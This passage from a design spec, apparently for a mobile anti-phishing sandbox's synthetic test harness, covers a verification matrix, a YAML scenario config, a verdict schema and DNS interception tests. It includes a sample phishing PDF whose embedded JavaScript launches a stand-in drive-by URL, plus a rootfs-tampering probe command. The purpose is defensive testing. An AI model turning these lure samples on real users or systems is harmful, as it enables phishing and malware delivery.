DESCRIPTION:SECURITY ALERT: Remove Trojan Immediately!
END:VALARM
END:VEVENT
END:VCALENDAR
```

#### 2. Deceptive Phishing PDF (`Invoice_Q4.pdf`)
A valid PDF document engineered with a synthetic `/OpenAction` dictionary referencing embedded JavaScript:

```text
%PDF-1.7
1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >> endobj
3 0 obj << /Type /Action /S /JavaScript /JS (app.alert("Your software is outdated. Launching update..."); app.launchURL("https://c2-drop.internal/scenarios/driveby", true);) >> endobj
...
```

#### C. Expected Sandbox Behavior & Non-APK Parsing Assertions
1. **MIME Interception:**
   * Intercepts `Content-Type: text/calendar` and `Content-Type: application/pdf`.
2. **Static Parser Assertions:**
   * `.ics` Parser detects:
     * High alarm frequency (`RRULE` interval $< 60\text{ minutes}$).
     * Deceptive social engineering keywords in `SUMMARY` and `DESCRIPTION`.
     * Embedded malicious URLs inside event body.
   * `.pdf` Parser detects:
     * Suspicious `/OpenAction` dictionary.
     * Embedded `/JavaScript` action tag attempting URI launches.
3. **Expected Threat Score & Verdict:**
   * `.ics` Payload: `Score = 85 / 100`, Verdict: `MALICIOUS_CALENDAR_SPAM`.
   * `.pdf` Payload: `Score = 88 / 100`, Verdict: `MALICIOUS_ACTIVE_PDF`.

---

## 5. Comprehensive Verification & Compliance Matrix

The following matrix establishes the formal mapping between all **16 Defense Rules (Rules A through P)** defined in `SYSTEM_DESIGN_PLAN.md`, their corresponding synthetic test vectors in the test harness, asserted telemetry signals, expected verdicts, and client-side Gatekeeper actions.

| Rule ID & Title | Threat Vector Addressed | Test Scenario / Synthetic Vector in Harness | Asserted CDP / Network / Manifest Event | Expected Verdict JSON (`classification` & `score`) | Expected Gatekeeper / Client Enforcement Action | Pass / Fail Acceptance Criteria |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **Rule A**<br>Auth / Password Reset URL Classification | Token Burn: Headless crawlers consuming single-use auth / password reset tokens before user taps. | Ingest `/auth/verify?token=single_use_abc123` containing simulated one-time state destruction. | `Network.requestWillBeSent` NOT emitted for active clicks. Form submit bypassed. Only passive DNS/reputation inspected. | `SAFE_AUTHENTICATION_TOKEN`<br>Score: `0 / 100`<br>`action_policy: "PASSIVE_ONLY"` | DNS passes through. Notification prompt warns user token is preserved. | Pass: Single-use token on mock server remains unconsumed (`token_consumed == false`). |
| **Rule B**<br>Context-Aware Intent & Deep-Link Verifier | Unauthorized invocation of banking apps, UPI, or system settings via `intent://` URIs. | Scenario 3: Untrusted domain `claim-free-prize.internal` serving `intent://pay?...package=com.google.android.apps.nbu.paisa.user`. | CDP traps `intent://` navigation request. Verifier extracts target package and queries origin authority table. | `MALICIOUS_INTENT_HIJACK`<br>Score: `96 / 100`<br>`flag: "UNAUTHORIZED_INTENT_TARGET"` | Gatekeeper drops connection. Client surfaces modal warning detailing targeted package. | Pass: Origin authority mismatch confirmed; intent execution strictly blocked on client. |
| **Rule C**<br>Geo & Mobile Carrier Realism | Cloaked attacks serving benign content to foreign datacenter IPs; reserving malware for local mobile carriers. | Scenario 2 (Hop 3): Server validates `CF-IPCountry == 'IN'` and `X-Carrier-MCCMNC == '404-45'`. | Worker selects regional residential/carrier egress node. Requests to server carry authentic mobile carrier headers. | `MALICIOUS_CLOAKED_CHAIN`<br>Score: `92 / 100`<br>`flag: "GEOGRAPHIC_CLOAKING_EVADED"` | Gatekeeper blocks final destination domain `credential-harvest.banking-fraud.internal`. | Pass: Server egress log records carrier IP/headers; server delivers payload instead of cloak. |
| **Rule D**<br>"Safe View" Isolated Visual Stream | High-risk or opaque sites requiring human inspection without exposing local mobile phone to JS/DOM exploits. | Scenario 6: User requests access to an unrated page hosting complex scripts or botwall. | Cloud SBC renders DOM in headless Chromium; captures clean visual WebP stream / interactive DOM snapshots. | `STREAM_READY`<br>Score: `75 / 100`<br>`view_mode: "ISOLATED_STREAM"` | Client opens native visual player; zero HTML/JS executed locally on Android device. | Pass: Device loads 0 bytes of remote JavaScript; receives pristine visual frame stream. |
| **Rule E**<br>Crash-Triage & Reproducibility Heuristic | Browser engine crashers, V8 heap corruption, or zero-day memory denial-of-service. | Scenario 4: Controlled typed-array V8 heap exhaustion loop causing renderer crash. | Node A catches `Target.targetCrashed`. URL immediately dispatched to clean Node B. Node B reproduces crash $< 3\text{s}$. | `CRITICAL_RISK_BROWSER_CRASHER`<br>Score: `100 / 100`<br>`flag: "REPRODUCIBLE_OOM_EVENT"` | Gatekeeper returns `NXDOMAIN` permanently for domain. User alerted of crash exploit attempt. | Pass: Both independent nodes crash reproducibly; transient false-positive rejected. |
| **Rule F**<br>Sandbox Self-Defense & Node Containment | Sandbox escape attempts attempting to gain persistence or tamper with SBC filesystems. | Node detonates file attempting rootfs modification (`touch /bin/pwned`). OverlayFS layer discarded. | System verifies host rootfs is mounted `ro`. Post-detonation diff shows writes restricted strictly to volatile `tmpfs`. | `NODE_CONTAINMENT_VERIFIED`<br>Score: N/A (Internal Health Check) | Node state returned to clean baseline within $< 100\text{ ms}$; zero residual state across runs. | Pass: Hash of underlying rootfs unchanged; volatile RAM overlay unmounted cleanly. |
| **Rule G**<br>Encrypted Archive & DOM Password Extraction | Malware hidden inside encrypted `.zip` archives with extraction password displayed on landing page. | Scenario 5: Download `Salary_Statement.zip` (encrypted). Page DOM contains `"password: UnlockDoc2026!"`. | CDP traps `.zip` download. DOM text scraper extracts regex password. Archive unpacks inner synthetic APK. | `MALICIOUS_ENCRYPTED_PAYLOAD`<br>Score: `95 / 100`<br>`flag: "DOM_PASSWORD_UNLOCKED"` | Gatekeeper blocks domain. Client displays evidence showing decrypted trojan package. | Pass: Archive decrypted successfully using scraped DOM key; APK manifest analyzed. |
| **Rule H**<br>Fleet-Wide Herd Immunity (Threat Mesh) | Redundant sandbox detonations for widespread campaigns across thousands of client devices. | Worker A detonates new phishing URL and publishes payload SHA-256 hash to Redis Threat Mesh. | Node A publishes verdict to distributed cache. Client B encounters same URL/hash 5ms later. | `MALICIOUS_REPUTATION_MATCH`<br>Score: `98 / 100`<br>`cache_hit: true` | Client B Gatekeeper blocks link instantly ($0\text{ ms}$ delay) without second sandbox detonation. | Pass: Sandbox execution skipped for Client B; DNS blocked within $< 2\text{ ms}$ via local cache. |
| **Rule I**<br>Dynamic Link Flipping & Short Cache TTLs | Time-bombed sites: serving benign content during initial scan, then switching server response to malware. | Server returns benign HTML for 5 minutes, then flips `GET /download` to drop `malware.apk`. | Cached safe verdict expires after TTL ($15\text{ min}$). Gatekeeper triggers lightweight HTTP HEAD/redirect re-validation. | `MALICIOUS_PAYLOAD_FLIPPED`<br>Score: `96 / 100`<br>`flag: "HEADER_SIGNATURE_MISMATCH"` | Gatekeeper immediately revokes cached safe status; blocks domain and updates mesh. | Pass: Re-validation catches changed `Content-Type: application/vnd.android.package-archive`. |
| **Rule J**<br>User Override & Developer Bypass | Legitimate developer APK downloads or private enterprise portals blocked by strict policies. | Test user attempts to download custom benign APK from self-hosted GitHub release. | Threat prompt triggered on client. User taps "I understand risks, proceed anyway" + enters biometric PIN. | `USER_OVERRIDE_RECORDED`<br>Audit log generated on-device with cryptographic signature. | Gatekeeper temporarily unblocks domain for single session (60-minute bypass). | Pass: Biometric auth allows traffic; override logged in on-device audit ledger without deadlock. |
| **Rule K**<br>QR Code & Image Detection ("Quishing") | Attackers bypassing text URL regex parsers by distributing malicious links inside QR image attachments. | Ingest notification containing image attachment with embedded QR code targeting `c2-drop.internal`. | Scout on-device ML Kit barcode scanner decodes QR bitmap; extracts embedded URL; routes to sandbox. | `MALICIOUS_QUISHING_DETECTED`<br>Score: `98 / 100`<br>`source: "QR_BARCODE_DECODE"` | Gatekeeper blocks decoded target domain before user ever scans QR with external app. | Pass: Image decoded correctly; embedded malicious URL neutralized ahead of user interaction. |
| **Rule L**<br>Network Fault Tolerance & Fail-Safe Defaults | User taps link in poor network conditions (subway/offline) where cloud sandbox cannot be reached. | Simulate network blackout / cloud sandbox API timeout ($> 2000\text{ ms}$). | Gatekeeper timer exceeds 2000ms threshold. Engine enters configurable Fail-Safe policy mode. | `FAILSAFE_TIMEOUT_RELEASE`<br>Score: `UNKNOWN`<br>`status: "SANDBOX_UNREACHABLE"` | Gatekeeper allows network navigation while displaying cautionary system notification. | Pass: Network traffic does not deadlock; user is explicitly alerted of unverified status. |
| **Rule M**<br>Android Private DNS (DoT / Port 853) Interception | Android 9+ default Private DNS (DNS-over-TLS) bypassing local UDP 53 VPN interceptor. | Client initiates TLS connection to `1.1.1.1:853` or `dns.google:853` with DoT ClientHello. | Native `VpnService` traps TCP/UDP port 853 traffic and cleanly rejects / drops handshake. | `DOT_INTERCEPTION_SUCCESS`<br>OS resolver gracefully falls back to local loopback DNS. | All DNS queries routed through local loopback resolver `127.0.0.1:53` under Gatekeeper control. | Pass: DoT bypass prevented; zero DNS queries escape to public resolvers over port 853. |
| **Rule N**<br>Tripwire / Read Receipt Prevention | SMS smishing links embedding unique tracking tokens (`?phone_hash=...`) to confirm active victim. | Scenario 7: Ingest URL with high-entropy query token `https://smish.internal/l?uid=8a9f`. | Zero-Footprint Triage queries root domain metadata/WHOIS only; does NOT execute HTTP GET on unique path. | `MALICIOUS_SUSPECT_INFRASTRUCTURE`<br>Score: `85 / 100`<br>`flag: "ZERO_FOOTPRINT_BLOCK"` | Gatekeeper blocks domain at root level. Mock server telemetry verifies 0 hits on `/l?uid=8a9f`. | Pass: Server assertion confirms tracking parameter tripwire remained 100% unburned. |
| **Rule O**<br>Botwall & CAPTCHA Cloaking (Opaque Site Rule) | Threat sites hiding malicious content behind persistent Cloudflare Turnstile or hCaptcha walls. | Scenario 6: Unrated/new domain presents persistent unresolvable Turnstile challenge. | Sandbox active interaction times out after 3000ms. DOM parser identifies anti-analysis botwall tokens. | `SUSPICIOUS_OPAQUE`<br>Score: `75 / 100`<br>`flag: "SHIELDED_ANTI_ANALYSIS_WALL"` | Gatekeeper alerts user of opaque site; offers strictly Safe View remote visual stream. | Pass: Opaque site flagged as suspicious; user protected from solving challenge locally. |
| **Rule P**<br>Multi-Vector Non-APK Mobile Payloads | Mobile attack vectors outside APKs: calendar spam (`.ics`), deceptive `.pdf`, and `.mobileconfig`. | Scenario 8: Ingest calendar invite with 15-minute alarm flood and deceptive antivirus scareware text. | Sandbox MIME parser intercepts `.ics` stream. Analyzes `RRULE` frequency, `VALARM`, and URL contents. | `MALICIOUS_NON_APK_PAYLOAD`<br>Score: `85 / 100`<br>`flag: "ICS_ALARM_FLOOD_DETECTED"` | Gatekeeper intercepts download/import intent, alerting user of calendar flooding scam. | Pass: Calendar invitation parsed and blocked; zero alarm entries injected into device calendar. |

---

## 6. Automated Regression & Test Runner Specification

To operationalize the verification matrix within continuous integration (CI/CD) and automated hardware QA testing, the test harness defines a formal 4-Stage Verification Pipeline.

```
+--------------------------------------------------------------------------------------------------+
|                              4-STAGE AUTOMATED REGRESSION PIPELINE                               |
+--------------------------------------------------------------------------------------------------+
                                                                                                    
   [ STAGE 1: INGESTION & TRIGGER ]                                                                 
   • Test Runner loads scenario from scenarios.yaml                                                
   • Injects synthetic URL into Scout mock or client Notification Listener                          
   • Asserts URL normalization, tracking token striping, and unverified queue dispatch              
                                     │                                                              
                                     ▼                                                              
   [ STAGE 2: EXECUTION & CDP ASSERTIONS ]                                                         
   • Bare-metal SBC worker pulls URL from dispatch queue                                           
   • Executes headless Chromium with CDP event recording hooks                                      
   • Asserts: Timer acceleration fired (setTimeout bypassed)                                       
   • Asserts: Target CDP events captured (downloadWillBegin, requestWillBeSent, targetCrashed)     
                                     │                                                              
                                     ▼                                                              
   [ STAGE 3: THREAT VERDICT JSON ASSERTIONS ]                                                     
   • Static Manifest & Payload Analysis Engine evaluates extracted artifacts                        
   • Validates output JSON against formal JSON Schema                                              
   • Asserts: Threat classification, risk score bounds (0-100), and itemized threat flags          
   • Asserts: Cache TTL assigned according to domain reputation                                    
                                     │                                                              
                                     ▼                                                              
   [ STAGE 4: GATEKEEPER & DNS ASSERTIONS ]                                                        
   • Test Runner issues DNS query to client-side Gatekeeper loopback VPN (127.0.0.1:53)             
   • Asserts DNS resolution behavior:                                                              
     - Malicious: NXDOMAIN / 127.0.0.1 sinkhole within < 10ms                                      
     - Safe: Upstream IP resolved instantly                                                        
     - Pending: Held for max 1500ms before resolution or user confirmation sheet                   
   • Asserts notification delivery on Android UI mock bus                                          
```

### 6.1 Test Harness Configuration Specification (`scenarios.yaml`)
Scenarios are declaratively defined in a central test runner configuration file:

```yaml
version: "1.0"
harness_settings:
  mock_server_base_url: "https://chille-test.internal:8443"
  telemetry_endpoint: "https://chille-test.internal:8443/api/telemetry"
  sandbox_dispatcher_url: "http://10.0.0.1:8000/inspect"
  gatekeeper_dns_host: "127.0.0.1"
  gatekeeper_dns_port: 5353
  max_execution_timeout_ms: 5000

test_suites:
  - id: "suite_driveby_apk"
    name: "Drive-by Download Verification Suite"
    scenarios:
      - id: "SCENARIO_01_BLOB_DRIVEBY"
        rule_target: "RULE_01_DRIVEBY"
        url: "https://c2-drop.internal/scenarios/driveby?mode=blob"
        expected_cdp_events:
          - event: "Page.downloadWillBegin"
            params:
              suggestedFilename: "Urgent_Security_Fix.apk"
          - event: "Page.downloadProgress"
            params:
              state: "completed"
        expected_verdict:
          classification: "MALICIOUS_DRIVEBY_DOWNLOAD"
          min_score: 90
          required_flags:
            - "HAZARDOUS_PERMISSION_ACCESSIBILITY"
            - "HAZARDOUS_PERMISSION_SMS_INTERCEPT"
            - "SILENT_DOWNLOAD_TRIGGERED"
        expected_gatekeeper:
          dns_response: "NXDOMAIN"
          max_latency_ms: 15

      - id: "SCENARIO_04_CRASH_TRIAGE"
        rule_target: "RULE_E_CRASH_TRIAGE"
        url: "https://exploit-lab.internal/scenarios/browser_crasher"
        expected_cdp_events:
          - event: "Target.targetCrashed"
        expected_verdict:
          classification: "CRITICAL_RISK_BROWSER_CRASHER"
          min_score: 100
          required_flags:
            - "FATAL_RENDERER_CRASH"
            - "REPRODUCIBLE_OOM_EVENT"
        expected_gatekeeper:
          dns_response: "NXDOMAIN"
          max_latency_ms: 20
```

### 6.2 Threat Verdict JSON Schema Definition
All SBC workers and sandbox endpoints must emit standardized verdict payloads validated against this JSON Schema:

```json
{
  "$schema": "https://json-schema.org/draft/2020-12/schema",
  "title": "ChilleThreatVerdict",
  "type": "object",
  "required": [
    "verdict_id",
    "target_url",
    "normalized_domain",
    "classification",
    "threat_score",
    "threat_flags",
    "evidence",
    "cache_ttl_seconds",
    "timestamp"
  ],
  "properties": {
    "verdict_id": { "type": "string", "format": "uuid" },
    "target_url": { "type": "string", "format": "uri" },
    "normalized_domain": { "type": "string" },
    "classification": {
      "type": "string",
      "enum": [
        "BENIGN_SAFE",
        "MALICIOUS_DRIVEBY_DOWNLOAD",
        "MALICIOUS_CLOAKED_CHAIN",
        "MALICIOUS_INTENT_HIJACK",
        "CRITICAL_RISK_BROWSER_CRASHER",
        "MALICIOUS_ENCRYPTED_PAYLOAD",
        "SUSPICIOUS_OPAQUE",
        "MALICIOUS_SUSPECT_INFRASTRUCTURE",
        "MALICIOUS_NON_APK_PAYLOAD",
        "SAFE_AUTHENTICATION_TOKEN"
      ]
    },
    "threat_score": {
      "type": "integer",
      "minimum": 0,
      "maximum": 100
    },
    "threat_flags": {
      "type": "array",
      "items": { "type": "string" }
    },
    "evidence": {
      "type": "object",
      "properties": {
        "redirect_hops": { "type": "integer" },
        "dropped_files": {
          "type": "array",
          "items": {
            "type": "object",
            "properties": {
              "filename": { "type": "string" },
              "sha256": { "type": "string" },
              "mime_type": { "type": "string" },
              "extracted_permissions": { "type": "array", "items": { "type": "string" } }
            }
          }
        },
        "intercepted_intents": { "type": "array", "items": { "type": "string" } },
        "crash_reproduced": { "type": "boolean" }
      }
    },
    "cache_ttl_seconds": { "type": "integer", "minimum": 0 },
    "timestamp": { "type": "string", "format": "date-time" }
  }
}
```

### 6.3 Local DNS Test Harness & DoT Interception
The test harness deploys a mock authoritative DNS resolver (`MockDNSDaemon`) running on `127.0.0.1:5353` that controls zones for all test domains (`*.internal`, `*.mock`). 

To verify **Rule M (Android Private DNS Interception)** without external root access:
1. The test runner spawns a synthetic client socket targeting port 853 (`tls://127.0.0.1:853` and `tls://1.1.1.1:853`).
2. The Android `VpnService` TUN interface must trap the packet, refuse the TLS handshake on port 853, and force the resolver to emit standard UDP port 53 DNS request packets.
3. The test runner asserts that all query payloads match the local loopback DNS interceptor logs and are never transmitted in the clear to public upstream DoT servers.

### 6.4 Performance Benchmarks & SLA Assertion Gates
Every automated QA run against physical SBC hardware must satisfy strict Service Level Agreements (SLAs) to prevent regression in user experience:

```
+---------------------------------------------------------------------------------------------------+
| SLA METRIC                          | TARGET SLA         | MAXIMUM TOLERABLE | FAILURE ACTION     |
+-------------------------------------+--------------------+-------------------+--------------------+
| Local Cache Hit DNS Resolution      | < 2 ms             | 10 ms             | Block Pipeline     |
| Pre-Scan Sandboxing (Cold Start)    | < 1200 ms          | 2000 ms           | Performance Alert  |
| Timer-Accelerated Detonation        | < 1500 ms          | 3000 ms           | Warning            |
| Crash-Triage Re-test (Node A -> B)  | < 2500 ms          | 4000 ms           | Performance Alert  |
| OverlayFS Volatile Reset Latency    | < 80 ms            | 150 ms            | Block Pipeline     |
| Scout URL Normalization Overhead    | < 5 ms             | 15 ms             | Warning            |
+---------------------------------------------------------------------------------------------------+
```

---

## 7. Implementation Recommendations & Cross-Squad Alignment

To ensure seamless integration between the test harness and the remaining Project Chille engineering squads, Squad 4 establishes the following integration interfaces:

1. **Alignment with Squad 1 (Sandbox Engine & Runtime):**
   * Squad 1 must expose standardized CDP event callbacks for `Page.setDownloadBehavior`, `Network.requestWillBeSent`, and `Target.targetCrashed`.
   * Squad 1's OverlayFS reset script must output execution timestamps to verify the $< 100\text{ ms}$ reset SLA.
2. **Alignment with Squad 2 (Security & Threat Intelligence):**
   * Squad 2's lightweight static AXML parser must consume the synthetic dummy APK packages generated by Squad 4 and emit hazard score values matching the 0–100 scale specified in Section 6.2.
   * Squad 2's password scraping heuristics must be tested against the regex variants deployed in Scenario 5.
3. **Alignment with Squad 3 (Mobile Systems - Android Native):**
   * Squad 3 must integrate the loopback DNS sinkhole mechanism with Squad 4's `scenarios.yaml` runner to enable local unit and integration testing without needing external mobile network connectivity.
   * Squad 3's Private DNS fallback logic (Port 853 interception) must be verified against the test harness DoT rejector.

---

## 8. Summary of Research Conclusions

The Safe Synthetic Test Harness specified herein provides Project Chille with an exhaustive, zero-risk adversarial simulation platform. By decoupling attack simulation from live malware risks and implementing high-fidelity emulation of modern browser-based evasion techniques—from multi-hop carrier cloaking to encrypted archive trojans and browser crasher exploits—the test harness establishes a verifiable, reproducible foundation for continuous quality assurance and threat defense compliance across the entire mobile protection lifecycle.
